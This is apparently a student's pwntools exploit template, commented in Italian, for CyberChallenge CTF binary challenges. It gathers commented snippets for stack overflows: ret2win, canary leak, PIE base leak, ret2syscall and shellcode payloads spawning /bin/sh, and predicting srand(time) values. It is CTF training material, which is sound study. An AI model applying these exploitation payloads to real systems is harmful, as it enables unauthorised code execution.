#!/usr/bin/env python3
# =============================================================================
#  PATTERN PWN - CyberBootCamp
#  Canovaccio con tutto quello che ho gia' usato. Tengo i pezzi che servono
#  e cancello il resto in base alla challenge. Ordine consigliato:
#    1) checksec  2) trova offset  3) scegli la tecnica  4) leak se serve PIE/canary
# =============================================================================

from pwn import *
import ctypes
import time

# -----------------------------------------------------------------------------
#  SETUP
# -----------------------------------------------------------------------------
DEBUG = 0                                   # 1 = log debug + process locale, 0 = remote
GDB   = 0                                   # 1 = lancia con gdb attaccato (serve tmux)

if DEBUG:
    context.log_level = "debug"

biname = "./BINARYNAME"                      # <--- cambia
context.binary = exe = ELF(biname)          # imposta anche context.arch = 'amd64'
context.terminal   = ['tmux', 'splitw', '-v']
context.gdb_binary = 'pwndbg'

HOST, PORT = "cyberchallenge.diag.uniroma1.it", "0000"   # <--- cambia porta

# libc solo se serve (srand/rand, o ret2libc con libc data)
# libc = ELF("./libc.so.6")                 # la libc del binario
# libc_rt = ctypes.CDLL("libc.so.6")        # la libc di sistema, per srand/rand

# -----------------------------------------------------------------------------
#  CONNESSIONE  (tieni UNA delle tre)
# -----------------------------------------------------------------------------
if GDB:
    p = gdb.debug(biname, gdbscript='''
    break main
    continue
    ''')
elif DEBUG:
    p = process(biname)
else:
    p = remote(HOST, PORT)

# =============================================================================
#  1) OFFSET fino al return address
#     - a mano: data_padding + rbp(8) + ret
#     - oppure cyclic: manda cyclic(200), guarda in gdb cosa c'e' in rsp/rip,
#       e cyclic_find(b'...') ti da' l'offset
# =============================================================================
# p.sendline(cyclic(200))
# offset = cyclic_find(0x6161616161616161)   # valore letto da gdb
data_size = 32          # byte del buffer fino a rbp  <--- cambia
rbp_size  = 8           # rbp salvato (x64)
offset    = data_size + rbp_size

# =============================================================================
#  2) GADGET - stampa tutti quelli disponibili e poi commenta il for
# =============================================================================
rop = ROP(exe)
# for addr, gadget in rop.gadgets.items():
#     print(hex(addr), gadget.insns)

# dopo aver letto l'output, o cerco a mano:
# pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
# ret     = rop.find_gadget(['ret'])[0]        # per allineare lo stack (movaps)
# oppure uso gli indirizzi esatti che ho letto:
# pop_rdi = 0x401xxx
# syscall = 0x401xxx

# stringhe / simboli dentro il binario
# binsh = next(exe.search(b"/bin/sh\x00"))     # search() -> iteratore, next() prende il primo
# win   = exe.symbols["win"]
# target= exe.symbols["funzione"]

# =============================================================================
#  TECNICA A - ret2win  (c'e' una funzione win(), NX+noPIE, no canary)
# =============================================================================
# win = exe.symbols["win"]
# ret = rop.find_gadget(['ret'])[0]            # allineamento: se win usa system()/printf
# payload  = b"A"*data_size + b"B"*rbp_size
# payload += p64(ret)                          # togli se non serve allineare
# payload += p64(win)
# p.sendlineafter(b">", payload)

# =============================================================================
#  TECNICA B - canary: leak e poi rimetti
#     il canary finisce in byte 00: va mandato un byte in piu' per "bucarlo"
#     e leggere il leak; poi lo si rimette identico nel payload finale
# =============================================================================
# payload = b"D"*data_size + b"G"              # 1 byte extra sovrascrive il null del canary
# p.send(payload)
# p.recvuntil(b">")
# leak = p.recvline()
# canary = u64(b"\x00" + leak[45:52])          # <--- taglia alla posizione giusta, rimetti il null
# log.info(f"canary = {hex(canary)}")
#
# final  = b"D"*data_size
# final += p64(canary)                         # canary al suo posto
# final += b"B"*rbp_size
# final += p64(ret)                            # allineamento (spesso serve)
# final += p64(win)                            # oppure una catena ROP
# p.sendlineafter(b">", final)

# =============================================================================
#  TECNICA C - PIE: leak di un simbolo noto -> base
# =============================================================================
# p.recvuntil(b">")
# p.send(b"qualcosa")
# leak = int(p.recvline()[15:29], 16)          # <--- isola l'indirizzo stampato
# pie_base = leak - exe.symbols["sussy"]       # leak - offset_statico_del_simbolo
# log.info(f"pie base = {hex(pie_base)}")
# exe.address = pie_base                        # cosi' exe.symbols/search sono gia' rebasati
# win = exe.symbols["win"]
# # per i gadget con PIE: addr_statico + pie_base
# payload = b"A"*data_size + b"B"*rbp_size + p64(win)
# p.send(payload)

# =============================================================================
#  TECNICA D - ret2syscall / ROP: execve("/bin/sh", 0, 0)  (rax=59)
#     serve: pop rax; pop rdi; pop rsi; pop rdx; syscall ; e "/bin/sh" da qualche parte
#     (se non c'e' in memoria, scrivilo prima in un .bss writable)
# =============================================================================
# pop_rax = 0x0           # pop rax ; ret
# pop_rdi = 0x0           # pop rdi ; ret   (oppure gadget multipli come nei miei exploit)
# pop_rsi = 0x0           # pop rsi ; ret
# pop_rdx = 0x0           # pop rdx ; ret
# syscall = 0x0           # syscall
# binsh   = next(exe.search(b"/bin/sh\x00"))
#
# payload  = b"A"*data_size + b"B"*rbp_size
# payload += p64(pop_rax) + p64(59)
# payload += p64(pop_rdi) + p64(binsh)
# payload += p64(pop_rsi) + p64(0)
# payload += p64(pop_rdx) + p64(0)
# payload += p64(syscall)
# p.sendlineafter(b">", payload)

# --- variante con rop.call() (piu' pulita, quando basta) ---
# rop = ROP(exe)
# rop.call("funzione", [arg1, arg2, arg3])
# rop.raw(ret)                                 # per allineare se serve
# payload = b"A"*offset + rop.chain()
# p.sendline(payload)

# =============================================================================
#  TECNICA E - ret2shellcode  (stack eseguibile / RWX, "Stack: Executable")
#     di solito c'e' un leak dell'indirizzo del buffer; lo shellcode va dove salta
# =============================================================================
# sc = asm(shellcraft.amd64.linux.sh())        # con context.arch amd64 basta shellcraft.sh()
# # oppure a mano (execve /bin/sh):
# sc = asm("xor rax,rax; push rax; mov rbp,0x68732f2f6e69622f; push rbp;"
#          "mov rdi,rsp; xor rsi,rsi; xor rdx,rdx; mov rax,59; syscall")
# leak = int(p.recvuntil(b'th')[0:15])         # <--- leggi l'indirizzo del buffer
# payload = sc + b"A"*(data_size-len(sc)) + b"B"*rbp_size + p64(leak)
# p.sendlineafter(b">", payload)

# =============================================================================
#  TECNICA F - srand(time(NULL)) prevedibile  (password/token da rand())
# =============================================================================
# libc_rt = ctypes.CDLL("libc.so.6")
# libc_rt.srand.argtypes = [ctypes.c_int]
# libc_rt.srand(int(time.time()))              # stesso seed del server (sincronizza l'orologio!)
# val = libc_rt.rand()
# p.sendline(str(val).encode())

# =============================================================================
#  I/O - pattern ricorrenti
# =============================================================================
# p.recvuntil(b">")                 # scarta fino al prompt
# p.sendlineafter(b">", payload)    # aspetta prompt e manda + newline
# p.sendafter(b">", payload)        # come sopra ma senza newline
# p.send(payload)                   # senza newline (usato quando c'e' read())
# print(p.recvline())               # ricevo bytes; il print li mostra come stringa
#
# leak = u64(p.recv(6).ljust(8, b"\x00"))       # 6 byte -> intero a 8 byte (indirizzi x64)
# leak = u64(p.recvline()[57:63].ljust(8, b"\x00"))

# =============================================================================
#  FINALE - prendi la shell / leggi la flag
# =============================================================================
p.interactive()
# in alternativa, se la flag esce da sola:
# while True:
#     print(p.recvline())
